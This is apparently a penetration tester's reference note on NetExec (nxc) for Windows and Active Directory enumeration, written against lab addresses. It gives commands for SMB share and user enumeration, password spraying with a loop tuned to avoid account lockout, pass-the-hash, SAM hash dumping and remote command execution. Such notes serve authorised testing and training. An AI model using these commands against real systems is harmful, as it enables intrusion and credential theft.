---
tags: [pentest, enumeration, smb, nxc, netexec, crackmapexec, recon, windows]
tool: netexec
phase: 3
---
# NetExec (nxc)

The successor to CrackMapExec. Swiss army knife for Windows/AD enumeration and exploitation via SMB, WinRM, LDAP, MSSQL, SSH, RDP, and more.

[[04 - Enumeration/00 - README|Folder index]]

## Install / verify

```bash
which nxc || pip install netexec --break-system-packages
```

## Core syntax

```bash
nxc <protocol> <target> -u <user> -p <password> [options]
```

## SMB enumeration

```bash
# Null session enum
nxc smb 10.10.10.10 -u '' -p '' --shares
nxc smb 10.10.10.10 -u '' -p '' --users
nxc smb 10.10.10.10 -u '' -p '' --groups
nxc smb 10.10.10.10 -u '' -p '' --pass-pol

# Authenticated enum
nxc smb 10.10.10.10 -u user -p 'pass' --shares
nxc smb 10.10.10.10 -u user -p 'pass' --users
nxc smb 10.10.10.10 -u user -p 'pass' --groups
nxc smb 10.10.10.10 -u user -p 'pass' --loggedon-users
nxc smb 10.10.10.10 -u user -p 'pass' --sessions
nxc smb 10.10.10.10 -u user -p 'pass' --disks

# Spider shares for interesting files
nxc smb 10.10.10.10 -u user -p 'pass' --spider 'Users' --regex '\.txt|\.xml|\.ini|\.conf|password'
```

## Credential testing

```bash
# Test single cred across a subnet
nxc smb 10.10.10.0/24 -u user -p 'pass'

# Password spray
nxc smb 10.10.10.10 -u users.txt -p 'Spring2024!' --continue-on-success

# Lockout-safe spray: ONE password across all users per round, then rotate.
# Outer loop = password -> each account gets a single attempt per round,
# which keeps you under account-lockout thresholds. -p takes a string, not a file.
while read -r pass; do
  echo "[*] Spraying: $pass"
  nxc smb 10.10.10.10 -u users.txt -p "$pass" --continue-on-success
done < passwords.txt

# Hash authentication (pass-the-hash)
nxc smb 10.10.10.10 -u admin -H 'aad3b435b51404eeaad3b435b51404ee:hash'
```

> [!warning] Why not just `-u users.txt -p passwords.txt`?
> Feeding nxc both files runs a cartesian product and iterates **user-outer /
> password-inner** — i.e. it throws every password at user #1 before moving on.
> That's exactly what trips a lockout policy. The loop above inverts the order:
> password-outer, so one round = one attempt per account.

> [!tip] Building the two input files
> `users.txt` = one username per line. `passwords.txt` = every candidate secret
> you've collected, deduped. Don't pair creds to the share/folder they were found
> in — a password in one user's folder may belong to a different account.

> [!danger] `(Guest)` after a `[+]` = false positive, NOT a valid login
> If the target has the Guest account enabled, SMB maps an unknown user or wrong
> password onto Guest, so nxc prints `[+] host\\user:pass (Guest)` for creds that
> aren't real. In a spray this looks like one account "succeeding" on *every*
> password — that's the tell. **Only trust `[+]` hits with no `(Guest)` tag.**
> The real cred is the one that fails on everything else and lands untagged.
>
> Example — only `fiona` (untagged) is real; every john/simon hit is Guest noise:
> ```
> [-] WIN-HARD\\fiona:wrongpass STATUS_LOGON_FAILURE
> [+] WIN-HARD\\fiona:48Ns72!bns74@S84NNNSl
> [+] WIN-HARD\\john:anything (Guest)
> ```

## Other protocols

```bash
# WinRM
nxc winrm 10.10.10.10 -u user -p 'pass'

# LDAP
nxc ldap 10.10.10.10 -u user -p 'pass' --users
nxc ldap 10.10.10.10 -u user -p 'pass' --groups

# MSSQL
nxc mssql 10.10.10.10 -u sa -p 'pass' -q 'SELECT @@version'

# SSH
nxc ssh 10.10.10.10 -u user -p 'pass'
```

## Pwn3d! indicator

When nxc shows `(Pwn3d!)` next to a host, you have admin access — you can dump SAM, execute commands, etc.

```bash
# If Pwn3d! — dump SAM hashes
nxc smb 10.10.10.10 -u admin -p 'pass' --sam

# Execute commands
nxc smb 10.10.10.10 -u admin -p 'pass' -x 'whoami'
```

## See also

- [[01 - enum4linux and enum4linux-ng]] — simpler SMB enum
- [[06 - nmap SMB Scripts]] — nmap-based SMB detection
